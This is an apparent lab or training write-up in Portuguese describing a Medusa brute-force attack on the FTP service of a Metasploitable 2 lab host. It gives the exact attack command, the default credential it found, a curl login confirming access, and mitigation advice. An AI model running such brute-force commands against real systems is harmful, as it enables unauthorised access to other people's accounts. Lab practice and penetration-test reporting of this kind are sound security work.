\# Ataque de força bruta em FTP com Medusa



\## Alvo

\- Serviço: FTP (porta 21)

\- Host: 172.18.0.10 (Metasploitable 2, rede `lab-net`)

\- Software: vsftpd 2.3.4



\## Comando utilizado

&#x20;   medusa -h 172.18.0.10 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -n 21 -t 4 -f -O evidencias/ftp.log



\## Resultado

\- Credencial válida encontrada: `msfadmin:msfadmin`

\- O Medusa parou na primeira credencial válida (`-f`), por isso as demais combinações não foram testadas.



\## Validação

&#x20;   curl -u msfadmin:msfadmin ftp://172.18.0.10/



A listagem retornou o diretório `vulnerable`, confirmando o acesso.



\## Mitigação

\- Trocar credenciais padrão.

\- Substituir FTP por SFTP ou FTPS, porque o FTP transmite senhas em texto claro.

\- Limitar tentativas de login (fail2ban) e monitorar logs.

